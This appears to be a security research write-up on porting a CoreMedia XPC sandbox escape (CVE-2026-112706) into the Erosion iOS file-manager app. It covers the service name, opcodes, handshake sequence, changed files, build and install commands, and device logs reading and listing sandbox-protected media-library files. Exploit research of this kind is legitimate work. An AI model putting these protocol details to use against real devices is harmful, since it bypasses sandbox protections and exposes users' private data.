<!--
[INPUT]: the confirmed CoreMedia bytestream XPC descriptor-vending escape
         (CVE-2026-112706) evidence in results/sandbox_escape_16e_2026-12-03.md
         and its CMFdLeak reference in JBApp/ExploitCore.swift; the official
         Erosion v0.3.1 source at commit 585a24a973d1ffa33bb71e48eab59a79cca505e1;
         the on-device console output of the integrated build.
[OUTPUT]: the port of the escape into Erosion (read-only fallback for
          worse_query -6), the exact files changed, the build and link proof,
          and the on-device CONTROL + READ + ENUMERATE receipt.
[POS]: per-lead write-up under root16e/. It extends the app/tweak lane from
       tweak_app_sandbox_escape_2026-12-03.md. It does not change the kernel-R/W
       verdict in ../README.md: this is a userspace sandbox escape, no kernel
       memory access, no write.
-->

# CoreMedia bytestream escape, ported into Erosion — device-verified on 23E254

Target (fixed): iPhone 16e / `iPhone17,5` / `t8140` / arm64e / iOS 26.4.1 /
build `23E254`, UDID `<DEVICE_UDID_16E>`. Evidence classes: **[O]**
observed on this device/build; **[I]** inferred from source; **[U]** unverified.


---

## 0. Verdict

The confirmed **CoreMedia bytestream XPC descriptor-vending escape**
(CVE-2026-112706) is now implemented inside **Erosion** and is **device-verified
on 23E254** end to end.

Highest rung reached: **DEVICE-VERIFIED** (READ and ENUMERATE, both oracle-enforced
in the same run and the same process as a denied control).

- CONTROL: Erosion's own `open()` of the probe path is `EPERM` (errno 1), and its
  own `opendir()` of the probe directory is `EPERM` (errno 1). **[O]**
- Escape: `mediaplaybackd` opens the same path with its own credentials and vends
  a descriptor; Erosion reads `4096/4096` bytes and lists `12` names. **[O]**

**Scope fence.** This is **READ / ENUMERATE / EXISTENCE ONLY**. There is no write
arm in the port and none is claimed: the daemon's own sandbox is the ceiling
(`-12203` access-denied beyond it, e.g. TCC, keychain, DCIM). No kernel exploit,
no code-signing bypass, no persistence.

---

## 1. What was built

A source port of the `CMFdLeak` reference (`JBApp/ExploitCore.swift`, `enum
CMFdLeak`) into Erosion, plus its wiring as a read-only fallback in the file
browser and the viewers.

### 1.1 New files (in the copied tree `results/tweak_app_16e_2026-12-03/Erosion_src/`)

| File | Role |
|------|------|
| `Erosion/Exploits/coremedia_fdleak.h` | Public C API: `cmfd_available`, `cmfd_read`, `cmfd_list`, `cmfd_stat`, `cmfd_last_error`, `cmfd_selftest`. GPL-3.0 header, nullability-audited. |
| `Erosion/Exploits/coremedia_fdleak.m` | The port. Binds 5 `Fig*` from CoreMedia and 16 `libxpc` symbols by `dlopen`/`dlsym`; `CMFdSession` performs the `.rp1`→`.rp2`→`.org` memory-origin handshake and the `Curl` vending arm. |
| `Erosion/Exploits/CoreMediaFdLeak.swift` | Swift surface (`read`/`list`/`stat`/`selftest`/`fileItems`) and the `used` badge flag. |

`coremedia_fdleak.m` deliberately uses a private `void*`-based XPC ABI and never
imports `<xpc/xpc.h>`. That keeps the translation unit ARC-neutral, so **no
`project.pbxproj` change was needed** — the `Erosion` folder is a
`PBXFileSystemSynchronizedRootGroup`, so the three new files are auto-discovered.
The `-fno-objc-arc` plan from the working notes was therefore dropped as
unnecessary. **[O]**

### 1.2 Modified files

| File | Change |
|------|--------|
| `Erosion/bridge.h` | `#import "Exploits/coremedia_fdleak.h"`. |
| `Erosion/ErosionApp.swift` | On launch, after app-group resolution, runs `cmfd_selftest` for the file probe (READ arm) and for its parent directory (ENUMERATE arm), to `NSLog` and `print`. |
| `Erosion/FileManager/Helpers/FileHelpers.swift` | New `readFileData(_:)` (native read → CoreMedia fallback); `getFileDict`, `getFileText`, `conformsToPlistViewer`, `conformsToTextViewer`, `makeTemp` route through it. |
| `Erosion/FileManager/Browser/FileBrowserView.swift` | On `worse_query.grantAccess` failure (notably `-6`), `loadViaCoreMedia(failMsg:)` retries the listing through the escape; the directory-load `catch` does the same; a “Loaded via CoreMedia escape (read-only)” badge renders; a **CoreMedia Read Test** toolbar action runs the selftest to an alert. |

### 1.3 Protocol constants (re-derived from the reference, not from the prompt)

Service `com.apple.coremedia.mediaplaybackd.bytestream.xpc`; opcodes `'Curl'`
`0x4375726C`, `'.rp1'` `0x2E727031`, `'.rp2'` `0x2E727032`, `'.org'` `0x2E6F7267`;
recipient token `cinder27`; `CreationURL` via `FigXPCMessageSetCFURL`;
`FileOpenOptions = 0`; reply `ByteStreamDetails` → `ObjectID` / `EntireLength` /
`ServerPID` / `FileDescriptor` (dup via `xpc_dictionary_dup_fd`); refusal key
`.ErrorReturn` (`-12203` access-denied, `-17913` no-such-file, `-16158`
opcode-sealed). **[O]**

---

## 2. Build proof

Working tree: `results/tweak_app_16e_2026-12-03/Erosion_src/`, cloned from commit
`585a24a973d1ffa33bb71e48eab59a79cca505e1` (tag `0.3.1`).

Unsigned compile of the shipped sources:

```
xcodebuild -project Erosion.xcodeproj -scheme Erosion -configuration Release \
  -destination 'generic/platform=iOS' -derivedDataPath build/DD \
  clean build CODE_SIGN_IDENTITY="" CODE_SIGNING_REQUIRED=NO \
  CODE_SIGN_ENTITLEMENTS="" CODE_SIGNING_ALLOWED="NO"
```

→ `** BUILD SUCCEEDED **`, with `coremedia_fdleak.m` compiled for `arm64`. **[O]**

Link proof (`nm` on `Erosion.app/Erosion`):

```
0000000100004000 t _cmfd_available
0000000100005204 t _cmfd_error_desc
00000001000044e4 t _cmfd_last_error
00000001000055c8 t _cmfd_list
000000010000531c t _cmfd_read
0000000100005978 t _cmfd_selftest
0000000100005820 t _cmfd_stat
```

All six public entry points and the `CMFdSession` methods are present. **[O]**

Signing/install for the device run used the local wildcard dev profile
(`11e0fd07-…`, AppID `D74384M94C.*`, our UDID provisioned) via manual
`codesign`, then `xcrun devicectl device install app` of bundle id
`com.sptm-lab.Erosion` (kept distinct from the operator's installed
`com.jbdotparty.Erosion.D74384M94C`). The shipped `.entitlements` app group is
not reproducible under the wildcard profile, and is not needed by this vector.
`ldid` is absent on the host. **[O]**

---

## 3. Device receipt (the operative evidence)

Captured with
`xcrun devicectl device process launch --console --terminate-existing --device <DEVICE_UDID_16E> com.sptm-lab.Erosion`.
Full logs: `results/tweak_app_16e_2026-12-03/device_console_read_enumerate_2026-12-03.log`.

### 3.1 READ arm — `…/iTunes/MediaLibrary.sqlitedb`

```
CMFdLeak selftest — CoreMedia bytestream XPC descriptor vending
service: com.apple.coremedia.mediaplaybackd.bytestream.xpc
target : /private/var/mobile/Media/iTunes_Control/iTunes/MediaLibrary.sqlitedb
CONTROL: our own open() DENIED errno=1 (Operation not permitted)
bind:
  21/21 symbols resolved
handshake:
  connection created + resumed (lazy: proves nothing alone)
  leg '.rp1' -> dictionary err=0
  leg '.rp2' recipient=0 -> dictionary err=0
  leg '.org' begin=0 -> dictionary err=0
  leg '.org' complete=0 origin=yes
  established=1 replyTypes=[dictionary, dictionary, dictionary]
vend: ok=1 fd=6
  ObjectID=85015338571314689 EntireLength=0 ServerPID=0
  fstat: size=4096 uid=501 isDir=0
  pread(64B): 53514c69746520666f726d61742033001000...
  ascii: SQLite format 3......@  ........................................
  drained 4096/4096 B
```

### 3.2 ENUMERATE arm — `…/iTunes` (a directory)

```
target : /private/var/mobile/Media/iTunes_Control/iTunes
CONTROL: our own open() DENIED errno=1 (Operation not permitted)
CONTROL: our own opendir() DENIED errno=1 (Operation not permitted)
...
vend: ok=1 fd=6
  ObjectID=85015338571314945 EntireLength=0 ServerPID=0
  fstat: size=448 uid=501 isDir=1
  enumerate via fdopendir: 12 name(s)
    iTunesPrefs
    IC-Info.sidf
    MediaLibrary.sqlitedb
    MediaLibrary.sqlitedb-wal
    MediaLibrary.sqlitedb-shm
    iTunesSyncDeletes.plist
    iTunesControl
    iTunesPrefs.plist
    PlayCounts.plist.cig
    VoiceMemos.plist
    IC-Info.sidv
    iTunesCDB
```

### 3.3 Why this is proof, not a coincidence

The oracle discipline is enforced **inside one run of one process**: the CONTROL
denial and the escape success come from the same `cmfd_selftest` call. The
`fstat` reports `uid=501` (`mobile`, the daemon's credential, not Erosion's), and
the drained bytes begin `SQLite format 3` — the real header of
`MediaLibrary.sqlitedb`. A 64-byte peek could be a lucky mapping; draining the
whole 4096-byte object cannot. **[O]**

---

## 4. What this is **not**

- Not a kernel read/write primitive. The primitive is a userspace sandbox escape
  (a privileged daemon opening a client-chosen path). It does not change the
  standing kernel-R/W verdict in `../README.md`.
- Not a write primitive. No `pwrite`, no write arm; TCC/keychain/DCIM and the
  like return `-12203` and are out of reach.
- Not a replacement for the operator's installed Erosion. The verified build uses
  a separate bundle id, `com.sptm-lab.Erosion`.

---

## 5. Reproduce

```
cd results/tweak_app_16e_2026-12-03/Erosion_src
xcodebuild -project Erosion.xcodeproj -scheme Erosion -configuration Release \
  -destination 'generic/platform=iOS' -derivedDataPath build/DD \
  clean build CODE_SIGN_IDENTITY="" CODE_SIGNING_REQUIRED=NO \
  CODE_SIGN_ENTITLEMENTS="" CODE_SIGNING_ALLOWED="NO"
nm build/DD/Build/Products/Release-iphoneos/Erosion.app/Erosion | grep cmfd_
```

Sign for a provisioned device with the local wildcard dev profile, install with
`xcrun devicectl device install app`, then read the `(cmfd) selftest …` lines with
`xcrun devicectl device process launch --console`.

